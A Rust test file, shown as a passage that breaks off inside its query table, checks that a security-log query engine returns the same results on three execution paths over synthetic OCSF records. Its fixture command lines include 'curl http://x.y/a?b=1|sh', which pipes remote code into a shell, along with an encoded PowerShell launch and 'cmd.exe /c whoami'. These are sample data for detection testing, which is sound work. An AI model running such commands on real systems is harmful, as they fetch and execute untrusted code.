// SPDX-License-Identifier: AGPL-3.0-or-later

//! Round 2 review, lane C: adversarial three-way query parity.
//!
//! One fixed synthetic dataset (several segments: OCSF 1.9.0, 1.10.0 and 2.0.0 layouts, several
//! class_uids, two tenants) is written to a temp dir. Every query in the table runs on:
//!   - G1: `QueryEngine::execute_npl` (auto dispatch; counted as Gear-1 only when the engine
//!         reports `gear1-rust` or `header-only`),
//!   - G2: `QueryEngine::execute_npl_forced_gear2` (embedded DuckDB),
//!   - T0: `Tier0DetectionEngine::evaluate_batch` on the in-flight records (filter-kind only).
//! Results are normalized and diffed. All queries run first; the final assertion fails if any
//! divergence, crash, hang or one-sided error exists.
//!
//! Run (on the CT only):
//!   r2test r2_c_parity 3G 20m -- --nocapture --test-threads=1 r2_bug_three_way_parity
//! Env: R2_C_ONLY=<substring of query id>, R2_C_TIMEOUT=<secs per query, default 20>.
#![allow(dead_code)]

use nano_spool::detection::{Tier0DetectionEngine, Tier0RuleSpec};
use nano_spool::query::{parse_and_optimize, DuckDbConfig, QueryEngine};
use nano_spool::storage::live_store::write_segment_atomic_with_sidecar;
use nano_spool::storage::{SegmentReader, WriterConfig};
use nano_spool::types::{mint_uuidv8, OcsfRecord, OcsfVersion, RbacScope};
use serde_json::{json, Map, Value};
use std::collections::hash_map::DefaultHasher;
use std::collections::{BTreeMap, BTreeSet};
use std::hash::{Hash, Hasher};
use std::io::Write as _;
use std::sync::mpsc;
use std::sync::Arc;
use std::time::Duration;

const H: i64 = 3_600_000;
/// Hour-aligned base (21:00 UTC), so +3h lands exactly on the next UTC midnight.
const BASE: i64 = 498_861 * H;

// ------------------------------------------------------------------------------------------
// Dataset
// ------------------------------------------------------------------------------------------

fn set_path(obj: &mut Map<String, Value>, path: &str, v: Option<Value>) {
    let Some(v) = v else { return };
    let parts: Vec<&str> = path.split('.').collect();
    let mut cur = obj;
    for p in &parts[..parts.len() - 1] {
        let tmp = cur;
        let e = tmp
            .entry(p.to_string())
            .or_insert_with(|| Value::Object(Map::new()));
        if !e.is_object() {
            *e = Value::Object(Map::new());
        }
        cur = e.as_object_mut().unwrap();
    }
    cur.insert(parts[parts.len() - 1].to_string(), v);
}

fn pick(i: usize, xs: &[Option<Value>]) -> Option<Value> {
    xs[i % xs.len()].clone()
}

fn s(x: &str) -> Option<Value> {
    Some(Value::String(x.to_string()))
}
fn n(x: i64) -> Option<Value> {
    Some(json!(x))
}
fn f(x: f64) -> Option<Value> {
    Some(json!(x))
}
const NULL: Option<Value> = Some(Value::Null);
const MISS: Option<Value> = None;

fn t_off(i: usize) -> i64 {
    match i {
        0 => 0,
        5 => H - 1,
        6 => H,
        7 => H + 1,
        20 => 2 * H,
        21 => 3 * H,
        _ => (i as i64) * 97_000,
    }
}

fn attacks_variant(i: usize) -> Option<Value> {
    match i % 12 {
        0 => MISS,
        1 => NULL,
        2 => Some(json!([])),
        3 => Some(json!([{ "tactics": [], "technique": { "uid": "T1000" } }])),
        4 => Some(json!([{ "tactics": [{ "name": "Persistence", "uid": "TA0003" }], "technique": { "uid": "T1053" } }])),
        5 => Some(json!([{ "tactics": [{ "name": "Persistence" }, { "name": "Execution" }] }])),
        6 => Some(json!([
            { "tactics": [{ "name": "Execution" }] },
            { "tactics": [{ "name": "Persistence" }, { "name": "Defense Evasion" }] }
        ])),
        7 => Some(json!([{ "tactics": [{ "name": "persistence" }] }])),
        8 => Some(json!([{ "technique": { "uid": "T1059" } }])),
        9 => Some(json!([{ "tactics": null }])),
        10 => Some(json!([
            { "tactics": [{ "name": "" }] },
            { "tactics": [{ "name": "Execution" }, { "name": "Execution" }] }
        ])),
        _ => Some(json!([{ "tactics": [{ "uid": "TA0002" }] }])),
    }
}

/// Build one record from pattern index `i`. Layout follows `ver` (1.x names vs 2.0 names).
fn build(i: usize, uid: &str, class_uid: u32, ver: OcsfVersion, st_id: u16, leak: bool) -> OcsfRecord {
    let t = BASE + t_off(i);
    let v2 = matches!(ver, OcsfVersion::V2_0);
    let mut o = Map::new();
    o.insert("class_uid".into(), json!(class_uid));
    o.insert("category_uid".into(), json!(class_uid / 1000));
    o.insert("activity_id".into(), json!(1));
    o.insert("time".into(), json!(t));
    set_path(&mut o, "metadata.uid", s(uid));
    set_path(&mut o, "metadata.version", s(ver.as_str()));
    set_path(&mut o, "metadata.log_source", s("r2_c"));
    if leak {
        o.insert("tenant_marker".into(), json!("GLOBEX_LEAK"));
    }

    set_path(
        &mut o,
        "user.name",
        pick(i, &[
            s("Alice"), s("alice"), s("ALICE"), s("bob"), s("Ünïcode-Ñ"),
            s("日本語ユーザー"), s(""), NULL, MISS, s("bob"),
        ]),
    );
    set_path(
        &mut o,
        "val",
        pick(i, &[
            n(5), f(5.0), s("5"), n(10), s("10"), f(9.5), s("abc"), n(0), s(""), NULL, MISS,
            n(-3), s("007"),
        ]),
    );
    set_path(
        &mut o,
        "bytes",
        pick(i, &[
            n(100), n(0), n(2500), MISS, NULL, f(1.5), n(-7), n(9_007_199_254_740_993), n(100),
        ]),
    );
    set_path(&mut o, "div", pick(i, &[n(0), n(1), n(2), MISS]));
    set_path(&mut o, "grp", pick(i, &[s("a"), s("b"), s("A"), s(""), MISS, s("a"), s("c")]));
    set_path(
        &mut o,
        "message",
        pick(i, &[
            s("Error: disk full"), s("error"), s("ERROR in module"), s("no problem"),
            s("terror attack"), s(""), MISS, s("Fehler: größe überschritten"),
            s("error_code=5 retry"), s("multi\nline error"), s("path C:\\Windows\\System32"),
        ]),
    );
    let cmd = pick(i, &[
        s("PowerShell.exe -enc AAA="), s("powershell.exe -nop"), s("cmd.exe /c whoami"),
        s("café.exe --flag"), s(""), MISS, s("bash -c 'curl http://x.y/a?b=1|sh'"),
        s("a*b?c literal"),
    ]);
    let host = pick(i, &[s("HOST-1"), s("host-1"), s("host-2"), s("Host-3"), MISS]);
    let ip = pick(i, &[
        s("10.0.0.5"), s("10.0.1.7"), s("192.168.1.1"), s("172.16.0.1"), s("8.8.8.8"),
        s("not-an-ip"), s("2001:db8::1"), s("10.0.0.255"), s("10.0.1.0"), MISS, s(""),
    ]);
    if v2 {
        set_path(&mut o, "process.command_line", cmd);
        set_path(&mut o, "endpoint.host.name", host);
        set_path(&mut o, "network.src.ip", ip);
    } else {
        set_path(&mut o, "process.cmd_line", cmd);
        set_path(&mut o, "device.hostname", host);
        set_path(&mut o, "src_endpoint.ip", ip);
    }
    if let Some(a) = attacks_variant(i) {
        o.insert("attacks".into(), a);
    }
    set_path(
        &mut o,
        "unmapped.mixed",
        match i % 7 {
            0 => n(1),
            1 => s("1"),
            2 => f(1.0),
            3 => Some(json!(true)),
            4 => Some(json!({ "k": "v" })),
            5 => Some(json!([1, "two"])),
            _ => MISS,
        },
    );

    let payload = Value::Object(o);
    let wire_bytes = serde_json::to_vec(&payload).unwrap().len();
    OcsfRecord {
        id: mint_uuidv8(t, class_uid, 1, 0xC000 + i as u64 * 131 + uid.len() as u64 + hash_str(uid) % 100_000),
        event_time_ms: t,
        ingest_time_ms: t + 5,
        class_uid,
        ocsf_version: ver,
        source_type_id: st_id,
        source_type: format!("r2_c_{st_id}"),
        payload,
        wire_bytes,
        matched_rule_ids: Vec::new(),
    }
}

fn hash_str(x: &str) -> u64 {
    let mut h = DefaultHasher::new();
    x.hash(&mut h);
    h.finish()
}

struct Dataset {
    segs: Vec<Arc<SegmentReader>>,
    /// In-flight copies of the `acme` tenant records (what Tier-0 sees at ingest).
    acme: Vec<OcsfRecord>,
    globex_rows: usize,
}

fn build_dataset(dir: &std::path::Path) -> Dataset {
    // (segment id, tenant, class_uid, version, source_type_id, pattern range, extra dup patterns)
    let plan: Vec<(&str, &str, u32, OcsfVersion, u16, std::ops::Range<usize>, Vec<usize>)> = vec![
        ("c_s0", "acme", 1007, OcsfVersion::V1_9, 1, 0..14, vec![]),
        ("c_s1", "acme", 1007, OcsfVersion::V1_10, 1, 14..28, vec![14, 14]),
        ("c_s2", "acme", 3002, OcsfVersion::V1_10, 2, 28..38, vec![]),
        ("c_s3", "acme", 4001, OcsfVersion::V1_9, 3, 38..48, vec![]),
        ("c_s4", "acme", 1007, OcsfVersion::V2_0, 1, 48..60, vec![]),
        // Not class 2004: Tier-0 skips Detection Findings by design (detection.rs:1618).
        ("c_s5", "acme", 6003, OcsfVersion::V1_10, 4, 60..72, vec![]),
        ("c_s6", "globex", 1007, OcsfVersion::V1_10, 1, 0..8, vec![]),
    ];
    let mut segs = Vec::new();
    let mut acme = Vec::new();
    let mut globex_rows = 0usize;
    let mut next_uid = 0usize;
    for (seg_id, tenant, class_uid, ver, st_id, range, dups) in plan {
        let leak = tenant != "acme";
        let mut recs = Vec::new();
        for i in range.chain(dups.into_iter()) {
            let uid = if leak {
                format!("g{:03}", i)
            } else {
                let u = format!("a{:03}", next_uid);
                next_uid += 1;
                u
            };
            recs.push(build(i, &uid, class_uid, ver, st_id, leak));
        }
        if leak {
            globex_rows += recs.len();
        } else {
            acme.extend(recs.iter().cloned());
        }
        let path = dir.join(format!("{seg_id}.seg"));
        write_segment_atomic_with_sidecar(
            &path,
            recs,
            WriterConfig {
                segment_id: seg_id.to_string(),
                tenant_id: tenant.to_string(),
                ..WriterConfig::default()
            },
        )
        .unwrap_or_else(|e| panic!("write segment {seg_id}: {e:#}"));
        segs.push(Arc::new(
            SegmentReader::open_local(&path).unwrap_or_else(|e| panic!("open segment {seg_id}: {e:#}")),
        ));
    }
    Dataset { segs, acme, globex_rows }
}

fn acme_scope() -> RbacScope {
    RbacScope {
        tenant_id: Some("acme".to_string()),
        allowed_source_type_ids: None,
        denied_source_type_ids: Vec::new(),
        segment_row_masks: None,
    }
}

// ------------------------------------------------------------------------------------------
// Guarded execution
// ------------------------------------------------------------------------------------------

enum Guarded<T> {
    Done(T),
    Panic(String),
    Hang,
}

fn panic_msg(p: Box<dyn std::any::Any + Send>) -> String {
    if let Some(x) = p.downcast_ref::<&str>() {
        x.to_string()
    } else if let Some(x) = p.downcast_ref::<String>() {
        x.clone()
    } else {
        "<non-string panic payload>".to_string()
    }
}

fn run_guarded<T: Send + 'static>(
    func: impl FnOnce() -> T + Send + 'static,
    timeout: Duration,
) -> Guarded<T> {
    let (tx, rx) = mpsc::channel();
    let handle = std::thread::Builder::new()
        .name("r2c-worker".into())
        .stack_size(8 << 20)
        .spawn(move || {
            let r = std::panic::catch_unwind(std::panic::AssertUnwindSafe(func));
            let _ = tx.send(r.map_err(panic_msg));
        })
        .expect("spawn worker");
    match rx.recv_timeout(timeout) {
        Ok(Ok(v)) => {
            let _ = handle.join();
            Guarded::Done(v)
        }
        Ok(Err(m)) => Guarded::Panic(m),
        Err(_) => Guarded::Hang, // worker thread is leaked on purpose
    }
}

fn per_query_timeout() -> Duration {
    Duration::from_secs(
        std::env::var("R2_C_TIMEOUT")
            .ok()
            .and_then(|x| x.parse().ok())
            .unwrap_or(20),
    )
}

/// Abort the whole process if the test exceeds its total budget (the culprit is the last
/// `RUN` line in the log).
fn spawn_global_watchdog(secs: u64) {
    std::thread::spawn(move || {
        std::thread::sleep(Duration::from_secs(secs));
        println!("R2C GLOBAL WATCHDOG: test exceeded {secs}s, aborting (see last RUN line)");
        let _ = std::io::stdout().flush();
        std::process::abort();
    });
}

struct Raw {
    cols: Vec<String>,
    rows: Vec<BTreeMap<String, Value>>,
    truncated: bool,
    gear: String,
    sql: Option<String>,
}

fn exec_gear(
    engine: &Arc<QueryEngine>,
    segs: &Arc<Vec<Arc<SegmentReader>>>,
    q: &str,
    forced2: bool,
    rbac: &RbacScope,
) -> Guarded<Result<Raw, String>> {
    let engine = engine.clone();
    let segs = segs.clone();
    let q = q.to_string();
    let rbac = rbac.clone();
    run_guarded(
        move || {
            let res = if forced2 {
                engine.execute_npl_forced_gear2(&q, &segs, &rbac)
            } else {
                engine.execute_npl(&q, &segs, &rbac)
            };
            match res {
                Ok((qr, _)) => Ok(Raw {
                    cols: qr.columns.clone(),
                    rows: qr.rows.clone(),
                    truncated: qr.truncated,
                    gear: qr.executed_gear.clone(),
                    sql: qr.generated_sql.clone(),
                }),
                Err(e) => Err(short(&format!("{e:#}"), 400)),
            }
        },
        per_query_timeout(),
    )
}

fn exec_tier0(q: &str, recs: &Arc<Vec<OcsfRecord>>) -> Guarded<Result<Vec<String>, String>> {
    let q = q.to_string();
    let recs = recs.clone();
    run_guarded(
        move || {
            let spec = Tier0RuleSpec {
                rule_id: 1,
                rule_uid: "r2c".to_string(),
                name: "r2c".to_string(),
                tenant_id: None,
                npl_query: q,
                class_uid_hint: None,
                severity: "low".to_string(),
                enabled: true,
            };
            let (eng, rep) = match Tier0DetectionEngine::with_rules(vec![spec]) {
                Ok(x) => x,
                Err(e) => return Err(format!("with_rules: {}", short(&format!("{e:#}"), 300))),
            };
            if let Some(e) = rep.errors.first() {
                return Err(format!("rule load error: {}", short(&e.error, 300)));
            }
            if rep.skipped_tier1 > 0 {
                return Err("NA: classified Tier-1".to_string());
            }
            if rep.loaded != 1 {
                return Err(format!("rule not loaded (loaded={})", rep.loaded));
            }
            let matches = eng.evaluate_batch(&recs);
            let mut uids: Vec<String> = matches
                .iter()
                .map(|m| {
                    recs[m.record_index]
                        .payload
                        .pointer("/metadata/uid")
                        .and_then(|v| v.as_str())
                        .unwrap_or("<no-uid>")
                        .to_string()
                })
                .collect();
            uids.sort();
            Ok(uids)
        },
        per_query_timeout(),
    )
}

fn short(x: &str, max: usize) -> String {
    let one: String = x.chars().map(|c| if c == '\n' { ' ' } else { c }).collect();
    if one.chars().count() > max {
        let mut t: String = one.chars().take(max).collect();
        t.push_str("...");
        t
    } else {
        one
    }
}

// ------------------------------------------------------------------------------------------
// Normalization
// ------------------------------------------------------------------------------------------

fn num_canon(x: f64) -> String {
    if x.abs() >= 1e14 {
        // The last digits of a sum of floats depend on the order of its rows: Gear-1 has
        // 900719925474367.8 and Gear-2 900719925474368.0 for one group. Compare 12 digits.
        format!("{x:.11e}")
    } else if x.fract() == 0.0 {
        format!("{}", x as i64)
    } else {
        format!("{:.6e}", x)
    }
}

fn looks_numeric(x: &str) -> bool {
    !x.is_empty()
        && x.chars().any(|c| c.is_ascii_digit())
        && x.chars().all(|c| c.is_ascii_digit() || matches!(c, '+' | '-' | '.' | 'e' | 'E'))
}

fn loose_val(v: &Value) -> String {
    match v {
        Value::Null => String::new(),
        Value::Bool(b) => b.to_string(),
        Value::Number(nm) => nm.as_f64().map(num_canon).unwrap_or_else(|| nm.to_string()),
        Value::String(x) => {
            if looks_numeric(x) {
                if let Ok(fv) = x.parse::<f64>() {
                    if fv.is_finite() {
                        return num_canon(fv);
                    }
                }
            }
            x.clone()
        }
        other => other.to_string(),
    }
}

fn strict_row(r: &BTreeMap<String, Value>) -> String {
    serde_json::to_string(r).unwrap_or_else(|_| "<unserializable>".into())
}

/// Loose form: null == "" == missing column; ints, floats and numeric strings compare by value.
fn loose_row(r: &BTreeMap<String, Value>) -> String {
    let mut parts = Vec::new();
    for (k, v) in r {
        let lv = loose_val(v);
        if lv.is_empty() {
            continue;
        }
        parts.push(format!("{k}={lv}"));
    }
    parts.join(" \u{2502} ")
}

fn digest(rows: &[String]) -> String {
    let mut h = DefaultHasher::new();
    for r in rows {
        r.hash(&mut h);
    }
    format!("{:08x}", h.finish() as u32)
}

#[derive(Clone, Copy, PartialEq, Eq, Debug)]
enum Kind {
    /// Filter-only semantics: compared as the set of `metadata.uid` across G1, G2 and Tier-0.
    Filter,
    /// Row output, order unspecified (rows sorted before diffing).
    Unordered,
    /// Row output, order specified by the query.
    Ordered,
}

struct Q {
    id: String,
    kind: Kind,
    q: String,
}

#[derive(Clone)]
enum PathOut {
    Rows {
        strict: Vec<String>,
        loose: Vec<String>,
        truncated: bool,
        gear: String,
        cols: Vec<String>,
        sql: Option<String>,
    },
    Err(String),
    Panic(String),
    Hang,
    Na(String),
}

impl PathOut {
    fn summary(&self) -> String {
        match self {
            PathOut::Rows { strict, loose, truncated, gear, .. } => format!(
                "{}r {}/{}{}{}",
                strict.len(),
                digest(strict),
                digest(loose),
                if *truncated { " TRUNC" } else { "" },
                if gear.is_empty() { String::new() } else { format!(" [{gear}]") }
            ),
            PathOut::Err(e) => format!("ERR({})", short(e, 60)),
            PathOut::Panic(e) => format!("PANIC({})", short(e, 60)),
            PathOut::Hang => "HANG".to_string(),
            PathOut::Na(w) => format!("n/a({w})"),
        }
    }
    fn is_na(&self) -> bool {
        matches!(self, PathOut::Na(_))
    }
}

fn rows_out(raw: Raw, kind: Kind) -> PathOut {
    match kind {
        Kind::Filter => {
            let mut uids = Vec::new();
            for r in &raw.rows {
                match r.get("metadata.uid") {
                    Some(v) => uids.push(loose_val(v)),
                    None => {
                        return PathOut::Err(format!(
                            "row without metadata.uid column; cols={:?} row={}",
                            raw.cols,
                            short(&strict_row(r), 200)
                        ))
                    }
                }
            }
            uids.sort();
            PathOut::Rows {
                strict: uids.clone(),
                loose: uids,
                truncated: raw.truncated,
                gear: raw.gear,
                cols: raw.cols,
                sql: raw.sql,
            }
        }
        Kind::Unordered | Kind::Ordered => {
            let mut strict: Vec<String> = raw.rows.iter().map(strict_row).collect();
            let mut loose: Vec<String> = raw.rows.iter().map(loose_row).collect();
            if kind == Kind::Unordered {
                strict.sort();
                loose.sort();
            }
            PathOut::Rows {
                strict,
                loose,
                truncated: raw.truncated,
                gear: raw.gear,
                cols: raw.cols,
                sql: raw.sql,
            }
        }
    }
}

fn gear_out(g: Guarded<Result<Raw, String>>, kind: Kind) -> PathOut {
    match g {
        Guarded::Done(Ok(raw)) => rows_out(raw, kind),
        Guarded::Done(Err(e)) => PathOut::Err(e),
        Guarded::Panic(m) => PathOut::Panic(m),
        Guarded::Hang => PathOut::Hang,
    }
}

fn verdict(paths: &[(&str, &PathOut)]) -> &'static str {
    let live: Vec<&PathOut> = paths.iter().map(|(_, p)| *p).filter(|p| !p.is_na()).collect();
    if live.iter().any(|p| matches!(p, PathOut::Panic(_) | PathOut::Hang)) {
        return "CRASH";
    }
    let errs = live.iter().filter(|p| matches!(p, PathOut::Err(_))).count();
    if errs == live.len() {
        return "ALL-ERR";
    }
    if errs > 0 {
        return "ERR-MISMATCH";
    }
    if live.len() < 2 {
        return "SINGLE";
    }
    let mut strict_eq = true;
    let mut loose_eq = true;
    let (s0, l0) = match live[0] {
        PathOut::Rows { strict, loose, .. } => (strict, loose),
        _ => unreachable!(),
    };
    for p in &live[1..] {
        if let PathOut::Rows { strict, loose, .. } = p {
            if strict != s0 {
                strict_eq = false;
            }
            if loose != l0 {
                loose_eq = false;
            }
        }
    }
    if strict_eq {
        "MATCH"
    } else if loose_eq {
        "TYPE-ONLY"
    } else {
        "DIVERGE"
    }
}

fn print_path_detail(name: &str, p: &PathOut, max_rows: usize) {
    match p {
        PathOut::Rows { strict, truncated, gear, cols, sql, .. } => {
            println!("    [{name}] rows={} truncated={truncated} gear={gear} cols={cols:?}", strict.len());
            if let Some(q) = sql {
                println!("      SQL: {}", short(q, 1500));
            }
            for r in strict.iter().take(max_rows) {
                println!("      {}", short(r, 400));
            }
            if strict.len() > max_rows {
                println!("      ... ({} more rows)", strict.len() - max_rows);
            }
        }
        PathOut::Err(e) => println!("    [{name}] ERROR: {e}"),
        PathOut::Panic(e) => println!("    [{name}] PANIC: {e}"),
        PathOut::Hang => println!("    [{name}] HANG (per-query watchdog fired)"),
        PathOut::Na(w) => println!("    [{name}] n/a: {w}"),
    }
}

fn print_set_diff(a_name: &str, a: &PathOut, b_name: &str, b: &PathOut) {
    if let (PathOut::Rows { loose: la, .. }, PathOut::Rows { loose: lb, .. }) = (a, b) {
        let sa: BTreeSet<&String> = la.iter().collect();
        let sb: BTreeSet<&String> = lb.iter().collect();
        let only_a: Vec<&&String> = sa.difference(&sb).collect();
        let only_b: Vec<&&String> = sb.difference(&sa).collect();
        if only_a.is_empty() && only_b.is_empty() {
            if la != lb {
                println!("    diff {a_name} vs {b_name}: same row set, different order or multiplicity");
            }
            return;
        }
        println!(
            "    diff {a_name} vs {b_name}: only-{a_name}={} only-{b_name}={}",
            only_a.len(),
            only_b.len()
        );
        for r in only_a.iter().take(40) {
            println!("      only {a_name}: {}", short(r, 300));
        }
        for r in only_b.iter().take(40) {
            println!("      only {b_name}: {}", short(r, 300));
        }
    }
}

// ------------------------------------------------------------------------------------------
// Query table
// ------------------------------------------------------------------------------------------

fn query_table() -> Vec<Q> {
    let mut v: Vec<Q> = Vec::new();
    let mut counters: BTreeMap<String, usize> = BTreeMap::new();
    let mut add = |fam: &str, kind: Kind, q: String| {
        let c = counters.entry(fam.to_string()).or_insert(0);
        *c += 1;
        v.push(Q { id: format!("{fam}{:02}", *c), kind, q });
    };
    use Kind::{Filter as F, Ordered as O, Unordered as U};

    // ---- nested arrays (arr) ----
    for q in [
        r#"attacks[].tactics[].name="Persistence""#,
        r#"attacks[].tactics[].name="persistence""#,
        r#"attacks[].tactics[].name!="Persistence""#,
        r#"NOT attacks[].tactics[].name="Persistence""#,
        r#"attacks[].tactics[].name=*"#,
        r#"attacks[].tactics[].name="""#,
        r#"attacks[].tactics[].name!="""#,
        r#"attacks.tactics.name="Execution""#,
        r#"attacks.tactics.name!="Execution""#,
        r#"attacks[].technique.uid="T1059""#,
        r#"attacks[].tactics[].uid=TA0002"#,
        r#"elem(attacks, technique.uid="T1053")"#,
        r#"elem(attacks, tactics.name="Persistence")"#,
        r#"elem(attacks[].tactics, name="Persistence" AND uid="TA0003")"#,
        r#"elem(attacks.tactics, name="Persistence" AND uid="TA0003")"#,
        r#"attacks[].tactics[].name="Persistence" attacks[].tactics[].name="Execution""#,
        r#"attacks[].tactics[].name="Persistence" attacks[].tactics[].name="Defense Evasion""#,
        r#"attacks[].tactics[].name=/^Exec/"#,
        r#"attacks[].tactics[].name contains "evasion""#,
        r#"attacks[].tactics[].name icontains "evasion""#,
        r#"attacks[].tactics[].name IN ("Execution", "Defense Evasion")"#,
        r#"attacks[].tactics[].name NOT IN ("Execution", "Defense Evasion")"#,
        r#"* | where attacks[].tactics[].name="Persistence""#,
        r#"* | where attacks[].tactics[].name!="Persistence""#,
        r#"attacks=*"#,
        r#"attacks="""#,
        r#"attacks[].tactics=*"#,
    ] {
        add("arr", F, q.to_string());
    }
    for q in [
        "* | stats count by attacks[].tactics[].name",
        "* | stats count by attacks.tactics.name",
        "* | stats dc(attacks[].tactics[].name) as d, count(attacks[].tactics[].name) as c",
        "* | stats count(attacks[].tactics[].name) as c by class_uid",
        "attacks[].tactics[].name=* | table metadata.uid, attacks[].tactics[].name",
        "* | eval t=attacks[].tactics[].name | table metadata.uid, t",
        "* | top 5 attacks[].tactics[].name",
        "* | dedup attacks[].tactics[].name | table attacks[].tactics[].name",
        "* | stats values(attacks[].tactics[].name) as v",
        "* | mvexpand attacks | stats count",
        "* | stats min(attacks[].tactics[].name) as mn, max(attacks[].tactics[].name) as mx",
    ] {
        add("arr", U, q.to_string());
    }

    // ---- null / missing / types in search-stage filters (nul) ----
    for q in [
        r#"val!="5""#,
        r#"NOT val="5""#,
        r#"val=5"#,
        r#"val="5""#,
        r#"val=5.0"#,
        r#"val>5"#,
        r#"val>=5"#,
        r#"val<10"#,
        r#"val<=0"#,
        r#"val>"abc""#,
        r#"val="""#,
        r#"val!="""#,
        r#"val=*"#,
        r#"NOT val=*"#,
        r#"val=007"#,
        r#"val=7"#,
        r#"user.name!="alice""#,
        r#"user.name="""#,
        r#"user.name!="""#,
        r#"bytes>0"#,
        r#"bytes<1"#,
        r#"bytes=0"#,
        r#"bytes!=0"#,
        r#"bytes=1.5"#,
        r#"bytes>1"#,
        r#"bytes>=9007199254740993"#,
        r#"bytes=9007199254740992"#,
        r#"bytes=9007199254740993"#,
        r#"bytes<0"#,
        r#"nope="""#,
        r#"nope!="x""#,
        r#"nope=*"#,
        r#"NOT (grp="a" OR val=5)"#,
        r#"grp!="a" AND val!=5"#,
        r#"NOT (grp="a" AND val=5)"#,
        r#"grp!="a" OR val!=5"#,
        r#"NOT NOT grp="a""#,
        r#"grp="a""#,
        r#"unmapped.mixed=1"#,
        r#"unmapped.mixed="1""#,
        r#"unmapped.mixed=true"#,
        r#"unmapped.mixed.k="v""#,
        r#"unmapped.mixed=*"#,
        r#"unmapped.mixed>0"#,
    ] {
        add("nul", F, q.to_string());
    }

    // ---- where / eval after a pipe (evl) ----
    for q in [
        r#"* | where isnull(val)"#,
        r#"* | where isnotnull(val)"#,
        r#"* | where isnull(bytes)"#,
        r#"* | where isnull(nope)"#,
        r#"* | where val != "a""#,
        r#"* | where val != 5"#,
        r#"* | where val = 5"#,
        r#"* | where val > 5"#,
        r#"* | where bytes/div > 10"#,
        r#"* | where bytes+val > 100"#,
        r#"* | where NOT (grp="a" OR val=5)"#,
        r#"* | where grp!="a" AND val!=5"#,
        r#"* | eval y=bytes+1 | where y>1"#,
        r#"* | eval y=bytes/div | where isnull(y)"#,
        r#"* | eval y=bytes/div | where y="""#,
        r#"* | eval y=bytes/div | where y=0"#,
        r#"* | eval y=if(isnull(val),"N",if(val>5,"big","small")) | where y="small""#,
        r#"* | eval y=if(isnull(val),"N",if(val>5,"big","small")) | where y="N""#,
        r#"* | eval y=coalesce(val, grp, "dflt") | where y="dflt""#,
        r#"* | eval y=coalesce(nope, user.name) | where y="alice""#,
        r#"* | eval y=concat(user.name,"-",grp) | where y="-""#,
        r#"* | eval y=concat(user.name,"-",grp) | where y="alice-b""#,
        r#"* | eval y=concat(user.name,"-",nope) | where y=*"#,
        r#"* | eval y=val*2 | where y=10"#,
        r#"* | eval y=tonumber(val) | where y>=5"#,
        r#"* | eval y=tonumber(val) | where isnull(y)"#,
        r#"* | eval y=len(user.name) | where y=0"#,
        r#"* | eval y=len(user.name) | where y=9"#,
        r#"* | eval y=lower(user.name) | where y="alice""#,
        r#"* | eval y=upper(user.name) | where y="ÜNÏCODE-Ñ""#,
        r#"* | eval y=bytes%div | where y=0"#,
        r#"* | eval y=1/0 | where isnull(y)"#,
        r#"* | eval y=bytes-bytes | where y=0"#,
        r#"* | eval y=(val==5) | where y="true""#,
        r#"* | eval y=(val=="5") | where y="true""#,
        r#"* | eval y=(grp=="A") | where y="true""#,
        r#"* | eval y=(user.name==grp) | where y="true""#,
        r#"* | eval y=nullif(grp,"a") | where isnull(y)"#,
        r#"* | eval y=if(bytes>100 AND div>0, 1, 0) | where y=1"#,
        r#"* | eval y=if(bytes>100 OR isnull(div), 1, 0) | where y=1"#,
        r#"* | eval y=NOT (bytes>100) | where y="true""#,
        r#"* | where len(user.name) > 5"#,
        r#"* | where lower(grp)="a""#,
        r#"* | eval grp="z" | where grp="z""#,
        r#"* | eval user.name=upper(user.name) | where user.name="ALICE""#,
        r#"* | rename user.name as who | where who="alice""#,
        r#"* | rename grp as g | where g!="a""#,
        r#"grp="a" | where val>=5 | where bytes>=100"#,
    ] {
        add("evl", F, q.to_string());
    }
    for q in [
        "* | eval y=bytes/div | table metadata.uid, y",
        "* | eval y=bytes+val | table metadata.uid, y",
        "* | eval y=bytes%div | table metadata.uid, y",
        r#"* | eval y=if(val>5,"big","small") | stats count by y"#,
        r#"* | eval y=coalesce(val,"<none>") | stats count by y"#,
        "* | eval y=val+0 | stats count by y",
        "* | eval y=tostring(bytes) | table metadata.uid, y",
        "* | eval y=bytes*1.0, z=bytes+1 | table metadata.uid, y, z",
        "* | eval y=isnull(nope), z=isnull(val), w=isnull(user.name) | stats count by y, z, w",
        "* | eval y=len(message), z=substr(user.name,1,3), r=reverse(user.name) | table metadata.uid, y, z, r",
        "* | eval y=typeof(unmapped.mixed), z=typeof(val), w=typeof(bytes) | stats count by y, z, w",
        "* | eval y=round(bytes/3, 2), z=floor(bytes/7), c=ceil(val), a=abs(bytes) | table metadata.uid, y, z, c, a",
        r#"* | eval y=user.name+grp | table metadata.uid, y"#,
        r#"* | eval y=case(val>5,"hi", val>0,"mid", isnull(val),"null") | stats count by y"#,
        r#"* | eval y=toint(val), z=tonumber(user.name) | table metadata.uid, y, z"#,
        r#"* | eval y=min(bytes, val), z=max(bytes, val) | table metadata.uid, y, z"#,
        r#"* | eval y=sqrt(bytes), z=pow(val,2), l=log(bytes) | table metadata.uid, y, z, l"#,
        r#"* | eval y=replace(message, "error", "E"), m=match(message, "(?i)error") | table metadata.uid, y, m"#,
        r#"* | eval d=strftime(time, "%Y-%m-%d %H:%M:%S"), h=date_trunc("hour", time) | table metadata.uid, d, h"#,
        "* | stats count by grp | where count > 0",
        r#"grp="zzz" | stats count"#,
        r#"grp="zzz" | stats count by grp"#,
        r#"grp="zzz" | stats sum(bytes), avg(bytes), min(bytes), max(bytes), dc(grp)"#,
        "* | stats count as c by nope | where c > 0",
        "* | stats count by unmapped.mixed",
        "* | stats count by val",
        "* | stats count by bytes",
        "* | stats count by user.name",
        "* | stats count by grp",
    ] {
        add("evl", U, q.to_string());
    }

    // ---- sort / head / tail / dedup (ord) ----
    for q in [
        // More than five rows have the largest value and nPL gives ties no order, so only the
        // keys are specified. The next query has a tie-breaker and compares the rows.
        "* | sort -bytes | head 5 | table bytes",
        "* | sort -bytes, metadata.uid | head 5 | table metadata.uid, bytes",
        "* | sort bytes, metadata.uid | table metadata.uid, bytes",
        "* | sort bytes, metadata.uid | head 100 | table metadata.uid, bytes",
        "* | sort -bytes, metadata.uid | head 100 | table metadata.uid, bytes",
        "* | sort -val, metadata.uid | head 100 | table metadata.uid, val",
        "* | sort val, metadata.uid | head 100 | table metadata.uid, val",
        "* | sort val, metadata.uid | table metadata.uid, val",
        "* | sort user.name, metadata.uid | head 100 | table metadata.uid, user.name",
        "* | sort user.name, metadata.uid | table metadata.uid, user.name",
        "* | sort -user.name, metadata.uid | head 7 | table metadata.uid, user.name",
